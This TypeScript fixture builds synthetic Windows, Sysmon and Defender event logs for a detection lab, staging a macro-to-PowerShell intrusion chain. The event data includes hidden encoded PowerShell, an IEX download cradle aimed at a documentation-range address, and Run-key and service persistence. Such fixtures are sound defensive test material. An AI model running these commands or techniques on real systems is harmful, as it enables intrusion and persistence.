/**
 * Synthetic Windows events for ci/windows-lab.ts, in the form the Wazuh 5.0.0 agent sends them:
 * the XML of EvtRenderEventXml (no RenderingInfo, so no rendered message) on one line.
 * Written by hand from the Microsoft event schemas. Host, user, domain, SIDs, GUIDs and hashes are
 * made up; addresses are from the documentation ranges (RFC 5737).
 */
const NS = "http://schemas.microsoft.com/win/2004/08/events/event";
const HOST = "ws01.example.test";

type Ev = { name: string; note: string; matrix?: boolean; xml: string };

function system(provider: string, guid: string, eventId: number, channel: string, opts: { task?: number; opcode?: number; level?: number; keywords?: string; userSid?: string } = {}): string {
  return (
    `<System><Provider Name='${provider}' Guid='{${guid}}'/><EventID>${eventId}</EventID><Version>${opts.opcode === undefined ? 0 : 2}</Version>` +
    `<Level>${opts.level ?? 0}</Level><Task>${opts.task ?? 0}</Task><Opcode>${opts.opcode ?? 0}</Opcode><Keywords>${opts.keywords ?? "0x8020000000000000"}</Keywords>` +
    `<TimeCreated SystemTime='2026-12-20T10:15:30.1234567Z'/><EventRecordID>48213</EventRecordID><Correlation/>` +
    `<Execution ProcessID='812' ThreadID='4410'/><Channel>${channel}</Channel><Computer>${HOST}</Computer>` +
    (opts.userSid ? `<Security UserID='${opts.userSid}'/>` : `<Security/>`) +
    `</System>`
  );
}

const data = (pairs: Record<string, string>) =>
  `<EventData>${Object.entries(pairs).map(([k, v]) => `<Data Name='${k}'>${v}</Data>`).join("")}</EventData>`;

const event = (sys: string, body: string) => `<Event xmlns='${NS}'>${sys}${body}</Event>`;

const SEC = ["Microsoft-Windows-Security-Auditing", "54849625-5478-4994-A5BA-3E3B0328C30D"] as const;
const SYSMON = ["Microsoft-Windows-Sysmon", "5770385F-C22A-43E0-BF4C-06F5698FFBD9"] as const;
const USER_SID = "S-1-5-21-1111111111-2222222222-3333333333-1104";

export const EVENTS: Ev[] = [
  {
    name: "security-4625-failed-logon",
    note: "Security 4625, network logon, unknown user or bad password",
    matrix: true,
    xml: event(
      system(SEC[0], SEC[1], 4625, "Security", { task: 12544, keywords: "0x8010000000000000" }),
      data({
        SubjectUserSid: "S-1-0-0", SubjectUserName: "-", SubjectDomainName: "-", SubjectLogonId: "0x0",
        TargetUserSid: "S-1-0-0", TargetUserName: "alice", TargetDomainName: "EXAMPLE", Status: "0xc000006d",
        FailureReason: "%%2313", SubStatus: "0xc000006a", LogonType: "3", LogonProcessName: "NtLmSsp ",
        AuthenticationPackageName: "NTLM", WorkstationName: "ATTACKER01", TransmittedServices: "-",
        LmPackageName: "-", KeyLength: "0", ProcessId: "0x0", ProcessName: "-", IpAddress: "192.0.2.50", IpPort: "51544",
      }),
    ),
  },
  {
    name: "security-4688-process-creation",
    note: "Security 4688, encoded PowerShell started by cmd.exe",
    xml: event(
      system(SEC[0], SEC[1], 4688, "Security", { task: 13312 }),
      data({
        SubjectUserSid: USER_SID, SubjectUserName: "alice", SubjectDomainName: "EXAMPLE", SubjectLogonId: "0x3e7a1f",
        NewProcessId: "0x1a2c", NewProcessName: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        TokenElevationType: "%%1938", ProcessId: "0x10f4",
        CommandLine: "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        TargetUserSid: "S-1-0-0", TargetUserName: "-", TargetDomainName: "-", TargetLogonId: "0x0",
        ParentProcessName: "C:\\Windows\\System32\\cmd.exe", MandatoryLabel: "S-1-16-8192",
      }),
    ),
  },
  {
    name: "security-4720-user-created",
    note: "Security 4720, local account created",
    xml: event(
      system(SEC[0], SEC[1], 4720, "Security", { task: 13824 }),
      data({
        TargetUserName: "svc-backup2", TargetDomainName: "WS01", TargetSid: "S-1-5-21-1111111111-2222222222-3333333333-1120",
        SubjectUserSid: USER_SID, SubjectUserName: "alice", SubjectDomainName: "EXAMPLE", SubjectLogonId: "0x3e7a1f",
        PrivilegeList: "-", SamAccountName: "svc-backup2", DisplayName: "%%1793", UserPrincipalName: "-",
        HomeDirectory: "%%1793", HomePath: "%%1793", ScriptPath: "%%1793", ProfilePath: "%%1793",
        UserWorkstations: "%%1793", PasswordLastSet: "%%1794", AccountExpires: "%%1794", PrimaryGroupId: "513",
        AllowedToDelegateTo: "-", OldUacValue: "0x0", NewUacValue: "0x15", UserAccountControl: "%%2080 %%2082 %%2084",
        UserParameters: "%%1793", SidHistory: "-", LogonHours: "%%1797",
      }),
    ),
  },
  {
    name: "sysmon-1-process-create",
    note: "Sysmon 1, encoded PowerShell started by winword.exe",
    matrix: true,
    xml: event(
      system(SYSMON[0], SYSMON[1], 1, "Microsoft-Windows-Sysmon/Operational", { task: 1, level: 4, keywords: "0x8000000000000000", userSid: "S-1-5-18" }),
      data({
        RuleName: "-", UtcTime: "2026-12-20 10:15:30.120", ProcessGuid: "{6f1c0a1e-2b3c-6765-1a01-000000001f00}", ProcessId: "6700",
        Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", FileVersion: "10.0.26100.1",
        Description: "Windows PowerShell", Product: "Microsoft® Windows® Operating System", Company: "Microsoft Corporation",
        OriginalFileName: "PowerShell.EXE",
        CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        CurrentDirectory: "C:\\Users\\alice\\Documents\\", User: "EXAMPLE\\alice", LogonGuid: "{6f1c0a1e-2a00-6765-1fa7-3e0000000000}",
        LogonId: "0x3e7a1f", TerminalSessionId: "1", IntegrityLevel: "Medium",
        Hashes: "SHA256=0000000000000000000000000000000000000000000000000000000000000001",
        ParentProcessGuid: "{6f1c0a1e-2b30-6765-1901-000000001f00}", ParentProcessId: "4340",
        ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        ParentCommandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\alice\\Downloads\\invoice.docm\"",
        ParentUser: "EXAMPLE\\alice",
      }),
    ),
  },
  {
    name: "sysmon-3-network-connection",
    note: "Sysmon 3, PowerShell connects out on 443",
    xml: event(
      system(SYSMON[0], SYSMON[1], 3, "Microsoft-Windows-Sysmon/Operational", { task: 3, level: 4, keywords: "0x8000000000000000", userSid: "S-1-5-18" }),
      data({
        RuleName: "-", UtcTime: "2026-12-20 10:15:31.400", ProcessGuid: "{6f1c0a1e-2b3c-6765-1a01-000000001f00}", ProcessId: "6700",
        Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", User: "EXAMPLE\\alice", Protocol: "tcp",
        Initiated: "true", SourceIsIpv6: "false", SourceIp: "192.0.2.10", SourceHostname: HOST, SourcePort: "50122",
        SourcePortName: "-", DestinationIsIpv6: "false", DestinationIp: "198.51.100.23", DestinationHostname: "-",
        DestinationPort: "443", DestinationPortName: "https",
      }),
    ),
  },
  {
    name: "sysmon-11-file-create",
    note: "Sysmon 11, executable dropped in the user's temp directory",
    xml: event(
      system(SYSMON[0], SYSMON[1], 11, "Microsoft-Windows-Sysmon/Operational", { task: 11, level: 4, keywords: "0x8000000000000000", userSid: "S-1-5-18" }),
      data({
        RuleName: "-", UtcTime: "2026-12-20 10:15:33.010", ProcessGuid: "{6f1c0a1e-2b3c-6765-1a01-000000001f00}", ProcessId: "6700",
        Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        TargetFilename: "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe", CreationUtcTime: "2026-12-20 10:15:33.010", User: "EXAMPLE\\alice",
      }),
    ),
  },
  {
    name: "sysmon-13-registry-run-key",
    note: "Sysmon 13, Run key persistence",
    xml: event(
      system(SYSMON[0], SYSMON[1], 13, "Microsoft-Windows-Sysmon/Operational", { task: 13, level: 4, keywords: "0x8000000000000000", userSid: "S-1-5-18" }),
      data({
        RuleName: "-", EventType: "SetValue", UtcTime: "2026-12-20 10:15:34.500", ProcessGuid: "{6f1c0a1e-2b3c-6765-1a01-000000001f00}",
        ProcessId: "6700", Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        TargetObject: "HKU\\S-1-5-21-1111111111-2222222222-3333333333-1104\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
        Details: "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe", User: "EXAMPLE\\alice",
      }),
    ),
  },
  {
    name: "powershell-4104-script-block",
    note: "PowerShell 4104, script block with a download cradle",
    xml: event(
      system("Microsoft-Windows-PowerShell", "A0C1853B-5C40-4B15-8766-3CF1C58F985A", 4104, "Microsoft-Windows-PowerShell/Operational", { task: 2, opcode: 15, level: 5, keywords: "0x0", userSid: USER_SID }),
      data({
        MessageNumber: "1", MessageTotal: "1",
        ScriptBlockText: "IEX (New-Object Net.WebClient).DownloadString('https://198.51.100.23/a.ps1')",
        ScriptBlockId: "0b1d4e3a-7f2c-4c11-9a51-2e6a2f5b0c10", Path: "",
      }),
    ),
  },
  {
    name: "system-7045-service-installed",
    note: "System 7045, new service from the temp directory",
    xml: event(
      system("Service Control Manager", "555908D1-A6D7-4695-8E1E-26931D2012F4", 7045, "System", { level: 4, keywords: "0x8080000000000000", userSid: USER_SID }),
      data({ ServiceName: "UpdSvc", ImagePath: "C:\\Users\\alice\\AppData\\Local\\Temp\\upd.exe", ServiceType: "user mode service", StartType: "auto start", AccountName: "LocalSystem" }),
    ),
  },
  {
    name: "defender-1116-detection",
    note: "Defender 1116, EICAR test file detected",
    xml: event(
      system("Microsoft-Windows-Windows Defender", "11CD958A-C507-4EF3-B3F2-5FD9DFBD2C78", 1116, "Microsoft-Windows-Windows Defender/Operational", { level: 3, keywords: "0x8000000000000000", userSid: "S-1-5-18" }),
      data({
        "Product Name": "Microsoft Defender Antivirus", "Product Version": "4.18.25010.11", "Detection ID": "{0B6F0C9A-1F22-4C7B-9D6E-1A2B3C4D5E6F}",
        "Detection Time": "2026-12-20T10:15:35.000Z", "Threat ID": "2147519003", "Threat Name": "Virus:DOS/EICAR_Test_File",
        "Severity ID": "5", "Severity Name": "Severe", "Category ID": "42", "Category Name": "Virus",
        Path: "file:_C:\\Users\\alice\\Downloads\\eicar.com", "Detection User": "EXAMPLE\\alice",
        "Process Name": "C:\\Windows\\explorer.exe", "Action ID": "9", "Action Name": "Not Applicable",
      }),
    ),
  },
];
